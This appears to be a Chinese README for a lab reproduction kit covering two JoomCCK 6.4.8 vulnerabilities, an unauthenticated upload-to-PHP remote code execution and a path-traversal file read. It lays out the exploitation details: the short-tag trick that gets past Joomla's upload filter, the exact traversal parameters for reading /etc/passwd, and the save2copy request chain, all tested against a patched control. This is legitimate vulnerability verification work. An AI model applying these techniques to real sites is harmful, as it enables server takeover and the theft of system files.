# JoomCCK 6.4.8 漏洞复现交付（CVE-2026-155576 / CVE-2026-155579）

本目录是针对 Joomla 扩展 **JoomCCK 1.0–6.4.8** 两条公告的可复现环境 + 证据（同一镜像 digest）：

- **CVE-2026-155576**（未认证 RCE）：未认证访客通过记录复制任务 `save2copy` 把 Image 字段上传的
  jpg（正文是 PHP 代码）复制成 `uploads/video/<Y-m>/<time>_shell.php` 并执行；修复版 6.4.9 对同一请求返回 403。
  → `REPORT-CVE-2026-155576.md` / `poc/cve-2026-155576.py` / `evidence/CVE-2026-155576.pcap`
- **CVE-2026-155579**（未认证任意文件读取）：未认证访客在提交记录时给 Video 字段塞入未知子键
  （`fullpath` 带 `../` 目录遍历），随后调用 `task=files.download` 让站点生成并回传 ZIP 归档，
  从而读取服务器任意文件（PoC 读到容器 `/etc/passwd` 与 `/etc/hostname`）；修复版 6.4.9 对同一请求
  返回 `303 No file in storage`。
  → `REPORT-CVE-2026-155579.md` / `poc/cve-2026-155579.py` / `evidence/CVE-2026-155579.pcap`

两条结论均为 **PASS**。

## 目录

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（镜像 digest、瘦身审计、外部 tar 哈希、两条 CVE 结论/证据字段） |
| `REPORT-CVE-2026-155576.md` | CVE-2026-155576 详细复现报告（前置条件、环境、步骤、判定依据、对照、边界） |
| `REPORT-CVE-2026-155579.md` | CVE-2026-155579 详细复现报告（前置条件、环境、步骤、判定依据、对照、边界） |
| `poc/cve-2026-155576.py` | CVE-2026-155576 独立 PoC（8 项检查；末行 `REPRO_VERDICT: PASS ...`） |
| `poc/cve-2026-155579.py` | CVE-2026-155579 独立 PoC（9 项检查；末行 `REPRO_VERDICT: PASS ...`） |
| `evidence/CVE-2026-155576.pcap` | 241 帧真实抓包（含本次 nonce 与触发请求/响应） |
| `evidence/CVE-2026-155579.pcap` | 217 帧真实抓包（含本次 nonce 与触发请求/响应） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |

镜像 tar 不在本交付目录内，由交付人放在外部目录；校验和以 `MANIFEST.json` 的
`image.tar_sha256` 与 `image.tar_bytes` 为准（不要依赖 `.tar.sha256` 伴生文件）。

## 镜像

- 镜像 tag 为 `joomcck:6.4.8`（构建时也按内部约定打了带 `<prefix>/` 的本地 tag，两者 digest 相同；
  `<prefix>` 见插件 `config.json` 的 `image_prefix`）。镜像 digest：
  `sha256:5b4ef8d6b755d3399d2f173343f732952f92ab70a43f6184741163cec25b00d9`。
- 导入与校验（在存放 tar 的外部目录里）：

  ```bash
  sha256sum *.tar          # 与 MANIFEST.json 的 image.tar_sha256 比对
  stat -c%s *.tar          # 与 MANIFEST.json 的 image.tar_bytes 比对（917647872 字节）
  docker load -i <校验通过的那个 tar 文件>
  docker images            # 查导入后的镜像名：joomcck:6.4.8
  ```

- 内容：`debian:bookworm-slim` + apache2 2.4.72 + PHP 8.2（mod_php）+ MariaDB 10.11 + Joomla 5.4.12；
  官方发布包 `com_joomcck_v6.4.8_j4.zip`（未改动，端口 80）与 `com_joomcck_v6.4.9_j4.zip`（修复版对照，端口 8080）。
  数据库（MariaDB datadir）随镜像落盘，无需外部 DB。两条 CVE 共用同一已瘦身镜像（digest 相同）。
- 两个站点（同一镜像、两个 Apache 监听）：

  | 容器端口 | DocumentRoot | JoomCCK | 用途 |
  |---|---|---|---|
  | 80 | `/var/www/html` | **6.4.8** | 受害目标 |
  | 8080 | `/var/www/html-fixed` | **6.4.9** | 修复版对照 |

- 数据库种子（`joomla` / `joomla_fixed` 两库都有）：
  - Section `Media Library`（id=2，`categories=0`，`access=1`）→ Type `Media Upload`（id=2，访客可提交
    `submission.submission=1`，`autopublish=1`）→ Field `Photo`（id=6，image，Upload 模式，`subfolder=image`）
    与 Field `Clip`（id=7，video，`subfolder=video`，`allow_download=1`，`enable_ffmpeg=0`，`max_count=0`），
    两字段 `core.field_submit_access=1`（Public）。
  - 组件参数：`general_upload=uploads`（`JPATH_ROOT/uploads`）、`folder_format=Y-m`。
  - 底座镜像（JoomCCK 6.4.4 实验镜像）自带的旧种子（section 1 / type 1：Audio、Password、Extended 空壳字段
    与记录 1）仍在库中，与这两条 CVE 无关。
- 启动（建议只绑 127.0.0.1；端口可自选；两条 CVE 的 PoC 都可用同一个容器，也可分开起）：

  ```bash
  docker run -d --name joomcck-648-lab -p 127.0.0.1:18480:80 -p 127.0.0.1:18481:8080 joomcck:6.4.8
  # 或另一组端口/容器名（CVE-2026-155579 示例）：
  # docker run -d --name joomcck-648-r2 -p 127.0.0.1:18482:80 -p 127.0.0.1:18483:8080 joomcck:6.4.8
  ```
  启动后约 5–10 秒才可用（entrypoint 先起 MariaDB 并等就绪，再起 Apache）。容器内不申请任何特权，
  不需要 `--privileged` / `--network host` / 额外 `--cap-add`。
- 默认凭据（实验用，**弱口令**，请勿原样用于任何对外环境）：
  - Joomla 超级管理员：`admin` / `JoomlaAdmin#2026`（后台 `/administrator/`）
  - 数据库：库 `joomla`（对照站 `joomla_fixed`），用户 `joomla` / `JoomlaLab2026`（仅 127.0.0.1）
  - 站点名：`JoomCCK Lab (6.4.8)`（对照站 `JoomCCK Lab (patched 6.4.9)`）

## 一键验证

### CVE-2026-155576（RCE，示例端口 18480/18481）

```bash
# 1) 服务可用（两站点首页 200）
docker run -d --name joomcck-648-lab -p 127.0.0.1:18480:80 -p 127.0.0.1:18481:8080 joomcck:6.4.8
sleep 10
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18480/index.php     # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18481/index.php     # 200

# 2) PoC 单独运行（未认证触发；--control 默认 http://127.0.0.1:18481）
REPRO_NONCE=manual01 python3 poc/cve-2026-155576.py \
    --target http://127.0.0.1:18480 --control http://127.0.0.1:18481
#  末行：REPRO_VERDICT: PASS ...（8 项检查 [PASS]）

# 3) 带 nonce 绑定与抓包的严格验证（在交付目录里跑；需要本机 dumpcap；KIT = 插件 kit 目录）
KIT=<plugin-root>/kit
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-155576.py --cve CVE-2026-155576 \
    --target http://127.0.0.1:18480 \
    --capture-filter "tcp port 18480 or tcp port 18481" --iface lo \
    --project . --update-manifest
#  -> REPRO_VERIFY: PASS

# 4) 结构门禁（交付目录；tar 在外部目录时加 --tar-dir）
bash "$KIT/scripts/delivery-check.sh" . --tar-dir <外部 tar 目录>
#  -> DELIVERY_CHECK: PASS
```

手工观察（可选）：PoC 跑完后镜像内的落盘文件：

```bash
docker exec joomcck-648-lab sh -c 'ls -la /var/www/html/uploads/image/*/ /var/www/html/uploads/video/*/'
# 上传原图 uploads/image/2026-12/<t>_<md5>.jpg  +  复制出的 uploads/video/2026-12/<t>_shell.php
```

### CVE-2026-155579（任意文件读取，示例端口 18482/18483）

```bash
# 1) 服务可用（两站点首页 200）
docker run -d --name joomcck-648-r2 -p 127.0.0.1:18482:80 -p 127.0.0.1:18483:8080 joomcck:6.4.8
sleep 10
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18482/index.php     # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18483/index.php     # 200

# 2) PoC 单独运行（未认证触发；--control 默认 http://127.0.0.1:18483）
REPRO_NONCE=manual01 python3 poc/cve-2026-155579.py \
    --target http://127.0.0.1:18482 --control http://127.0.0.1:18483
#  末行：REPRO_VERDICT: PASS ...（9 项检查 [PASS]）

# 3) 带 nonce 绑定与抓包的严格验证（在交付目录里跑；需要本机 dumpcap；KIT = 插件 kit 目录）
KIT=<plugin-root>/kit
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-155579.py --cve CVE-2026-155579 \
    --target http://127.0.0.1:18482 \
    --capture-filter "tcp port 18482 or tcp port 18483" --iface lo \
    --project . --update-manifest
#  -> REPRO_VERIFY: PASS

# 4) 结构门禁（交付目录；tar 在外部目录时加 --tar-dir）
bash "$KIT/scripts/delivery-check.sh" . --tar-dir /home/wsl/chat/docker_tar
#  -> DELIVERY_CHECK: PASS
```

手工观察（可选）：

```bash
# 访客提交的记录（字段 JSON 里保留未知子键）与下载到的归档
docker exec joomcck-648-r2 mysql -ujoomla -pJoomlaLab2026 joomla \
  -e "SELECT id,title,fields FROM j_js_res_record ORDER BY id DESC LIMIT 1\G"
curl -s --noproxy '*' -D- \
  'http://127.0.0.1:18482/index.php?option=com_joomcck&task=files.download&fid=7&rid=7' \
  -o /tmp/leak.zip && unzip -l /tmp/leak.zip
```

## 已知现象（不是坏了）

- 容器启动需要 5–10 秒（MariaDB 先起）。
- 上传的 jpg 正文必须使用 `<?=` 短 echo 标签而不是 `<?php`：Joomla `InputFilter::isSafeFile()` 会拦截
  任何含 `<?php` 的上传内容（「File not uploaded for security reasons!」），而短标签扫描只针对
  `inc/phps/php3..8/txt/dat/tpl/tmpl` 等扩展名，`.jpg` 不受此限。
- CVE-2026-155576 第 2 步 `save2copy` 里 Image 字段的 `image` 要写成 `../image/<Y-m>/<已上传文件>`（相对 video 字段
  subfolder 的 `../` 路径穿越）——6.4.8 的 `copyFile()` 拼接源路径时不检查 `..`。日期目录取编辑页
  显示的已上传路径（本环境 `2026-12`）。
- CVE-2026-155576 第 3 步的复制文件名 `<time>_shell.php` 里 `<time>` 是服务器执行复制时的 `time()`；PoC 从复制后记录的
  编辑页（`jform[fields][7][files][]`）读回实际文件名，不猜。
- CVE-2026-155579 的 PoC 提交记录只用 `task=form.save`（普通投稿），不需要任何登录；访客提交的记录 `user_id=0`、
  `access=1`（Public），因此 `files.download` 的访问级检查放行（`record->user_id == guest id == 0`）。
- CVE-2026-155579 的 Video 字段**不要**带 `files` 键：只能带未知子键（如 `jform[fields][7][x_passwd][fullpath]`、
  `[realname]`），这样 6.4.8 的 `onPrepareSave()` 原样保存未知键，`files.download` 走
  `$value` 作为文件列表的分支。穿越路径为 `uploads/video/` + `../../../../../etc/passwd`
  （5 级 `..` → `/etc/passwd`，即 `JPATH_ROOT/<general_upload>/<subfolder>` 的深度）。
- CVE-2026-155579 的 ZIP 内 `/etc/passwd` 条目被 deflate 压缩，所以 PCAP 明文里看不到 passwd 原文（PoC 解包后校验）；
  `/etc/hostname` 只有 13 字节，ZIP 以 stored 保存，PCAP 里可搜到 `6308803bb75a`。
- 同一容器多次跑 PoC 会累加记录（id 递增）与上传文件（CVE-2026-155579 还会在 `JPATH_CACHE` 留下
  `unpack_first_<小写标题>.zip`，6.4.8 行为），不影响判定；要干净状态就删容器重建
  （镜像本身不含这些运行时文件）。
- 6.4.9 对照站对 `task=form.save2copy` 直接返回 HTTP 403 `Save not permitted`（`FormController::save()`
  新增 `if(task=='save2copy' && (!record[id] || !allowEdit(record))) throw 403`），因此 6.4.9 上复制链
  第一步就断了。
- 6.4.9 对照站对 CVE-2026-155579 同样提交的下载请求返回 HTTP 303（重定向到首页并提示 `No file in storage`），
  因为 6.4.9 的 `video::onPrepareSave()` 用 `array_intersect_key()` 丢弃未知键，`files.download()`
  也只接受 `#__js_res_files` 中有 `(id, filename)` 行的文件。
- 本镜像瘦身去掉了 ffmpeg（及其依赖 libLLVM/mesa/av* 等），Video 字段的 ffmpeg 功能不可用
  （`enable_ffmpeg=0`，两条 PoC 都不需要）；Joomla/JoomCCK 文件未改动。

## 安全声明

- 镜像里的口令（`admin` / `JoomlaAdmin#2026`、DB `JoomlaLab2026`）是**实验弱口令**，没有任何加固。
- 这是一个**故意存在未认证 RCE 与任意文件读取**的靶场镜像：**严禁**把 80 / 8080 端口暴露到公网或不可信网络；
  建议按上面的命令只绑定 `127.0.0.1`，用完 `docker rm -f joomcck-648-lab`（或 `docker rm -f joomcck-648-r2`）。
- 默认不要用 `docker run -P`（它会发布到宿主所有接口）。

## 边界：这个环境不展示什么

CVE-2026-155576：
- 只证明了 JoomCCK **6.4.8 免费包**在 Joomla 5.4.12 + PHP 8.2 + MariaDB、配置了「访客可提交」的
  Type（含 Upload 模式 Image 字段 + Video 字段）且 Web 服务器在 uploads 目录执行 PHP 时，未认证访客可以
  通过 `task=form.save2copy` 把上传的 jpg 复制成可执行的 `.php`（6.4.9 同请求 403）。
- 没有验证 Joomla 4.x、其它 Web 栈（Nginx/PHP-FPM）、`general_upload` 不在 Web 根内、其它上传字段组合；
  没有复现已失陷站点的清理。
- 按要求未做 NVD / CVE.org 扩展检索（无候选文档）。详见报告 §2（前置条件）与 §7（没测/边界）。

CVE-2026-155579：
- 只证明了 JoomCCK **6.4.8 免费包**在 Joomla 5.4.12 + PHP 8.2 + MariaDB、配置了「访客可提交」的
  Type（含 Video 字段、`allow_download=1`、`field_submit_access=1`）且记录为公开时，未认证访客可以
  通过 Video 字段未知子键 + `task=files.download` 读取服务器任意可读文件（6.4.9 同请求不产生归档）。
- 没有验证 Joomla 4.x、其它 Web 栈（Nginx/PHP-FPM）、其它上传字段（paytodownload 等）、不同
  `general_upload`/`subfolder`、需要登录或订阅的下载分支；没有测试不同穿越深度。
- 按要求未做 NVD / CVE.org 扩展检索（无候选文档）。镜像资产复用同产品上一项交付（digest 相同）。
  详见报告 §2（前置条件）与 §7（没测/边界）。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-155576 | PASS | 241 | evidence/CVE-2026-155576.pcap | poc/cve-2026-155576.py | REPORT-CVE-2026-155576.md | unauthenticated guest placed uploads/video/2026-12/1798218146_shell.php by POSTing task=form.save2copy (record copy) and GET ?c=<nonce> echoed 'RCE-RV-45df2bc2b178a3139ce207e1' (HTTP 200); control: the source .jpg is not executed and patched 6.4.9 answers HTTP 403 on the same request |
| CVE-2026-155579 | PASS | 217 | evidence/CVE-2026-155579.pcap | poc/cve-2026-155579.py | REPORT-CVE-2026-155579.md | unauthenticated guest stored unknown video-field keys via POST task=form.save and GET task=files.download&fid=7&rid=7 returned a ZIP containing etc_passwd_RV-553ef8bfc27f0e48bb4fb835.txt (/etc/passwd, 895 bytes) and etc_hostname_RV-553ef8bfc27f0e48bb4fb835.txt (/etc/hostname=6308803bb75a); controls: direct HTTP GET of /etc/passwd is 404, a record without the keys gives 303 'No file in storage', and patched 6.4.9 drops the keys and gives the same 303 |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
